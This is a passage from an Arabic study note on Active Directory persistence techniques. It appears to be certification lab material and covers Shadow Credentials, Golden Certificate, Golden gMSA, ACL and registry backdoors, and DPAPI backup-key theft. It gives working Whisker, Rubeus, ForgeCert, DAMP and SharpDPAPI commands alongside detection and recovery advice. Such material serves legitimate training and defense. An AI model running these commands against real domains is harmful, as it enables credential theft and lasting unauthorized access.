📌 **الشرط:** تكون عضو في **Key Admins** / **Enterprise Key Admins**، أو معاك **Write / GenericWrite / GenericAll** على الهدف.

![Shadow Credentials – مفتاحك في msDS-KeyCredentialLink](images/diag-shadow-creds.png)
*(1) key pair وشهادة self-signed ← (2) الـ public key بيتكتب كـ KeyCredential على الهدف ← (3-4) PKINIT كـ الهدف بالـ private key ← TGT ← (5) U2U ← الـ **NT hash** بتاع الهدف ("UnPAC-the-hash"). الباسورد الحقيقي ماتغيّرش، فالوصول بيعيش لحد ما حد يمسح الـ KeyCredential.*

```powershell
# Whisker (C#) – يضيف المفتاح ويطلّع أمر Rubeus جاهز
Whisker.exe add /target:dcorp-adminsrv$
Rubeus.exe asktgt /user:dcorp-adminsrv$ /certificate:<base64> /password:"<pass>" /ptt

# قائمة / حذف
Whisker.exe list /target:dcorp-adminsrv$
Whisker.exe remove /target:dcorp-adminsrv$ /deviceid:<guid>
```

```bash
# pyWhisker (Linux) + Certipy لتسجيل الدخول والـ hash
pywhisker.py -d "domain.local" -u "user" -p "pass" --target "victim$" --action add
certipy auth -pfx victim.pfx -dc-ip <DC>     # يطلّع TGT + NT hash
```

🕵️ **OPSEC / الكشف:** 🟡 راقب التعديل على `msDS-KeyCredentialLink` (Event 5136). تقنية نضيفة نسبيًا لأنها بتستخدم PKINIT شرعي، بس التعديل على الخاصية ملحوظ لو فيه auditing.

---

# 1️⃣2️⃣ Golden Certificate (ADCS)

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FForgeCert-181717?logo=github)](https://github.com/GhostPack/ForgeCert)
[![GitHub](https://img.shields.io/badge/GitHub-ly4k%2FCertipy-181717?logo=github)](https://github.com/ly4k/Certipy)

## الفكرة

لو الدومين عليه **ADCS** (Certificate Services)، الـ **CA** عنده **private key**. لو سرقت الـ private key ده (من سيرفر الـ CA)، تقدر **تزوّر شهادات** لأي يوزر، والشهادات دي بتشتغل للـ authentication (PKINIT) طول ما شهادة الـ CA صالحة (**سنين**). ده أقوى من Golden Ticket لأن تدوير `krbtgt` مش بيأثر عليه.

![Golden Certificate – تزوير شهادات بمفتاح الـ CA](images/diag-golden-cert.png)
*(1) أدمن على سيرفر الـ CA ← export للـ CA cert والـ private key ← (2) offline وفي أي وقت: شهادة بـ UPN = `administrator@domain` ← (3-4) PKINIT ← TGT + NT hash للأدمن. الشهادة المزوّرة **عمرها ما اتصدرت** فالـ revocation مش بيوقفها.*

```powershell
# 1) اسرق الـ CA private key من سيرفر الـ CA (كـ admin عليه)
SafetyKatz.exe "crypto::certificates /systemstore:local_machine /store:my /export" "exit"
# أو Certipy من Linux:
# certipy ca -backup -ca 'CORP-CA' -u user@domain -p pass

# 2) زوّر شهادة لأي يوزر بالـ CA key
ForgeCert.exe --CaCertPath ca.pfx --CaCertPassword <pass> --Subject "CN=User" --SubjectAltName "Administrator@domain.local" --NewCertPath admin.pfx --NewCertPassword <pass>

# 3) استخدم الشهادة للـ authentication
Rubeus.exe asktgt /user:Administrator /certificate:admin.pfx /password:<pass> /ptt
```

📌 **الشرح:** الخطوة 1 بتطلّع شهادة الـ CA + مفتاحها الخاص (ملف `.pfx`). الخطوة 2 بتعمل شهادة جديدة موقّعة بمفتاح الـ CA فتبان شرعية 100%. الخطوة 3 بتدخل بيها. (MITRE ATT&CK: **T1649**).
🕵️ **الكشف:** صعب — الشهادات المزوّرة شرعية تقنيًا. راقب export للـ CA private key، وشهادات بأرقام serial مش موجودة في قاعدة بيانات الـ CA.

> 🧪 **مثال تطبيقي:** بعد ما بقينا Enterprise Admin، دخلنا على سيرفر الـ CA وطلّعنا الـ CA certificate بالـ private key كـ `ca.pfx` (`certipy ca -backup` أو `SharpDPAPI certificates /machine`). بعد شهور، والـ krbtgt اتغيّر مرتين: `ForgeCert.exe --CaCertPath ca.pfx --CaCertPassword <pass> --Subject "CN=User" --SubjectAltName administrator@moneycorp.local --NewCertPath admin.pfx --NewCertPassword <pass>` ← `Rubeus.exe asktgt /user:moneycorp\administrator /certificate:admin.pfx /password:<pass> /ptt` ← رجعنا EA. الحل الوحيد: إعادة بناء الـ CA.

---

# 1️⃣3️⃣ Golden gMSA

[![GitHub](https://img.shields.io/badge/GitHub-Semperis%2FGoldenGMSA-181717?logo=github)](https://github.com/Semperis/GoldenGMSA)

## الفكرة

باسوردات الـ **gMSA** (Group Managed Service Accounts) بتتولّد من **KDS Root Key** بتاع الدومين. لو سرقت الـ KDS root key (محتاج صلاحيات عالية مرة واحدة)، تقدر **تحسب باسوردات كل الـ gMSA offline** — دلوقتي وفي المستقبل — من غير أي وصول للدومين تاني. ومفيش طريقة معروفة لتدوير الـ KDS root key ← persistence شبه دائمة.

![Golden gMSA – حساب باسوردات الـ gMSA offline](images/diag-golden-gmsa.png)
*(1) مرة واحدة كـ DA/EA: `kdsinfo` ← الـ KDS root key ← (2) `gmsainfo` ← الـ SID و `msDS-ManagedPasswordId` (أي يوزر يقدر يقراهم) ← (3-4) `compute` ← باسورد الـ gMSA النهارده **وبعد كل تغيير جاي**.*

```powershell
# 1) طلّع معلومات الـ gMSA
GoldenGMSA.exe gmsainfo

# 2) اسرق الـ KDS root key (مرة واحدة، محتاج صلاحيات)
GoldenGMSA.exe kdsinfo

# 3) احسب باسورد الـ gMSA offline
GoldenGMSA.exe compute --sid <gMSA-SID> --kdskey <base64-kds-key>
```

📌 **الشرح:** بعد ما تجيب الـ KDS root key، حساب الباسوردات مش محتاج أي صلاحيات ولا اتصال بالدومين ← تقدر تحسبها من برة تمامًا.
🕵️ **الكشف:** صعب جدًا — الحساب offline. راقب قراءة الـ KDS root key object (`CN=Master Root Keys,CN=Group Key Distribution Service,...`).

---

# 1️⃣4️⃣ Security Descriptors (WMI / WinRM / Registry Backdoors)

[![GitHub](https://img.shields.io/badge/GitHub-samratashok%2FRACE-181717?logo=github)](https://github.com/samratashok/RACE)
[![GitHub](https://img.shields.io/badge/GitHub-HarmJ0y%2FDAMP-181717?logo=github)](https://github.com/HarmJ0y/DAMP)

## الفكرة

بدل tickets أو memberships، بتعدّل الـ **Security Descriptors** (الـ ACLs) على خدمات ريموت على الـ DC بحيث **يوزر عادي** يقدر يعمل WMI / WinRM / يسحب hashes من غير ما يكون admin. تعديل دائم وبيعيش بعد reboot.

![Security Descriptor backdoors – WMI و PSRemoting و Remote Registry](images/diag-security-descriptors.png)
*بنعدّل الـ SDDL بتاع طريقة وصول ريموت على الـ DC لصالح يوزر عادي (`student1`): **WMI** (namespace `root\cimv2` + DCOM)، أو **PSRemoting** (session configuration)، أو **Remote Registry** (DAMP ← hash الـ DC$ ← Silver Ticket). مفيش تغيير في أي جروب.*

### فهم الـ SDDL

```text
ace_type;ace_flags;rights;object_guid;inherit_object_guid;account_sid
EX: A;CI;CCDCLCSWRPWPRCWD;;;SID
```

📌 **الشرح:** `A` = Allow، والـ rights حروف (زي `CC`=Create Child، `DC`=Delete Child، `SW`=Self Write، `RP`=Read Property، `WP`=Write Property، `WD`=Write DACL). و الـ SID في الآخر = لمين الصلاحية.

### فهم الـ SID

```text
S-1-5-21-<DOMAIN_SID>-1114
 │ │ │                                        └── RID (1114)
 │ │ └── Domain identifier
 │ └── Identifier Authority (5 = NT Authority)
 └── Revision
```

📌 **الـ Identifier Authority:** `0`=Null، `1`=World (مثلًا `S-1-1-0`=Everyone)، `2`=Local، `3`=Creator، `5`=NT Authority.

### WMI ريموت لغير الأدمن

```powershell
# RACE – على الـ DC لليوزر student1
Set-RemoteWMI -SamAccountName student1 -ComputerName dcorp-dc -namespace 'root\cimv2' -Verbose
# إزالة
Set-RemoteWMI -SamAccountName student1 -ComputerName dcorp-dc -namespace 'root\cimv2' -Remove -Verbose

# اختبار
Get-WmiObject -Class win32_operatingsystem -ComputerName dcorp-dc
```

### WinRM (PowerShell Remoting) لغير الأدمن

```powershell
Set-RemotePSRemoting -SamAccountName student1 -ComputerName dcorp-dc -Verbose
Set-RemotePSRemoting -SamAccountName student1 -ComputerName dcorp-dc -Remove   # إزالة
```

⚠️ مش ثابت بعد باتشات أغسطس 2020.

### سحب الـ Hashes ريموت (Registry Backdoor – DAMP)

```powershell
# بصلاحيات admin على الـ DC: ازرع الـ backdoor لـ student1
Add-RemoteRegBackdoor -ComputerName dcorp-dc -Trustee student1 -Verbose

# بعدها كـ student1 (يوزر عادي): اسحب الـ hashes في أي وقت
Get-RemoteMachineAccountHash -ComputerName dcorp-dc -Verbose      # hash الجهاز
Get-RemoteLocalAccountHash   -ComputerName dcorp-dc -Verbose      # hashes الـ SAM المحلي
Get-RemoteCachedCredential   -ComputerName dcorp-dc -Verbose      # domain cached credentials
```

📌 **الشرح:** **DAMP** بيعدّل الـ ACL على خدمة الـ Remote Registry ومفاتيح معيّنة، فيخلي يوزر عادي يقدر يقرا الـ hashes (machine، SAM، cached) من بعيد في أي وقت.
🕵️ **الكشف:** راقب تعديلات الـ SDDL على services الريموت وخدمة Remote Registry، وأي قراءة للـ SAM/SECURITY hives من حساب غير admin.

---

# 1️⃣5️⃣ Domain DPAPI Backup Key

[![GitHub](https://img.shields.io/badge/GitHub-GhostPack%2FSharpDPAPI-181717?logo=github)](https://github.com/GhostPack/SharpDPAPI)

## الفكرة

كل الـ master keys بتاعة DPAPI ليوزرز الدومين بتتشفّر **كمان** بمفتاح RSA واحد على الـ DC اسمه **Domain DPAPI Backup Key** (عشان لو اليوزر نسي باسورده يقدر يرجّع بياناته). يعني اللي معاه المفتاح ده يقدر يفك **بيانات DPAPI لأي يوزر في الدومين**: باسوردات المتصفحات، الـ cookies، الشهادات، الـ saved credentials، KeePass المحمي بـ DPAPI...

☠️ **ليه أقوى persistence؟** مايكروسوفت نفسها بتقول إن **مفيش طريقة رسمية مدعومة لتغيير أو تدوير** المفتاح ده على الـ DCs — يعني بيفضل صالح **للأبد** حتى بعد ما الـ krbtgt و كل الباسوردات تتغيّر.

![Domain DPAPI Backup Key](images/diag-dpapi-backupkey.png)
*(1) مرة واحدة كـ DA: `SharpDPAPI backupkey` ← ملف `.pvk` ← (2) بعد كده: انسخ masterkey files اليوزر + الـ blobs ← (3) كل masterkey ليه نسخة متشفّرة بالـ backup key ← (4) فكّها ← Credential Manager، Vault، browsers، certificates.*

## الاستخراج والاستخدام

```powershell
# بصلاحيات DA – بيسحب المفتاح من الـ DC (عن طريق LSA RPC)
SharpDPAPI.exe backupkey /nowrap
SharpDPAPI.exe backupkey /file:key.pvk            # يحفظه كملف

# بعد كده (في أي وقت): فك بيانات أي يوزر
SharpDPAPI.exe certificates /pvk:<backupkey_base64>
SharpDPAPI.exe credentials  /pvk:key.pvk
SharpDPAPI.exe triage       /pvk:key.pvk          # كل حاجة على الجهاز
SharpChrome.exe logins      /pvk:key.pvk          # باسوردات Chrome / Edge
```

📌 **الشرح:** `backupkey` بيجيب الـ private key بتاع الـ backup key (`G$BCKUPKEY_...`). بعد كده لأي جهاز توصله (حتى كـ local admin بس)، بتفك الـ master keys بتاعة **كل** اليوزرز اللي عملوا logon عليه، وبيها تفك الـ blobs. التفاصيل الكاملة لـ DPAPI في نوتة **Windows-Local-PrivEsc** (قسم DPAPI).

🕵️ **OPSEC / الكشف:** 🟡 الاستخراج نفسه طلب `LsaRetrievePrivateData` على الـ DC (ممكن يتكشف بالـ Event 4662 على object الـ `BCKUPKEY` لو الـ auditing متفعّل). أما الاستخدام بعد كده فـ **offline** ومش بيسيب أثر على الـ DC.

---

# 🛡️ الدفاع والتعافي (Defense & Recovery)

| التقنية | التعافي / الحماية |
|---|---|
| **Golden / Diamond Ticket** | غيّر باسورد `krbtgt` **مرتين** (بفاصل > عمر أطول tgt) — مرة واحدة مش كفاية |
| **Silver Ticket** | دوّر باسوردات حسابات الخدمات والأجهزة، فعّل **PAC validation** و AES |
| **DSRM** | دوّر الـ DSRM password يدوي، راقب `DsrmAdminLogonBehavior` |
| **Custom SSP / Skeleton Key** | **RunAsPPL** + **Credential Guard**، راقب `Security Packages` وتحميل DLL في LSASS |
| **DCShadow / SID History** | راقب تسجيل DCs جديدة، افحص `sidHistory` بانتظام |
| **AdminSDHolder** | رجّع الـ ACL للـ default، راقب `adminCount=1` |
| **ACL / DCSync backdoor** | دقّق صلاحيات الـ replication على الـ domain root، MDI على DCSync |
| **Shadow Credentials** | راقب `msDS-KeyCredentialLink` (Event 5136)، قلّل أعضاء Key Admins |
| **Golden Certificate** | احمِ الـ CA private key (HSM)، راقب export، جدّد الـ CA لو اتسرب |
| **Golden gMSA** | احمِ الـ KDS root key كـ tier-0، راقب قراءته |
| **DPAPI Backup Key** | مفيش تدوير رسمي ← امنع الوصول لـ DA من الأساس (tiering)، وراقب قراءة `BCKUPKEY` (Event 4662) |
| **Registry / WMI backdoors** | دقّق SDDL على services الريموت وخدمة Remote Registry |

> ☠️ **ملاحظة مهمة:** بعد اختراق كامل للدومين (Domain compromise)، الطريقة **الوحيدة المضمونة** للتخلص من كل الـ persistence هي إعادة بناء الـ Forest (أو على الأقل تدوير **كل** الأسرار: krbtgt مرتين، حسابات الخدمات، الـ DSRM، الـ CA key، الـ KDS root key، وفحص كل الـ ACLs و sidHistory و KeyCredentialLink). الـ DPAPI Domain Backup Keys تحديدًا **مينفعش تتغيّر**.

---

# 📚 المراجع

- [The Hacker Recipes – Forged Tickets (golden / silver / diamond)](https://www.thehacker.recipes/ad/movement/kerberos/forged-tickets)
- [HackTricks – Active Directory Methodology (Persistence)](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/index.html)
- [HackTricks – Security Descriptors](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/security-descriptors.html)
- [Semperis – Golden gMSA Attack](https://www.semperis.com/blog/golden-gmsa-attack/)
- [Hacking Articles – Domain Persistence: Golden Certificate](https://www.hackingarticles.in/domain-persistence-golden-certificate-attack/)
- [MITRE ATT&CK T1649 – Steal or Forge Authentication Certificates](https://attack.mitre.org/techniques/T1649/)
- [adsecurity.org – Sneaky AD Persistence (AdminSDHolder)](https://adsecurity.org/?p=1906)
- [ired.team – Abuse AdminSDHolder for Domain Admin Persistence](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence)
- [GitHub – jwardsmith/Active-Directory-Exploitation (Rights Abuse)](https://github.com/jwardsmith/Active-Directory-Exploitation#rights-abuse-persistence-using-acls)

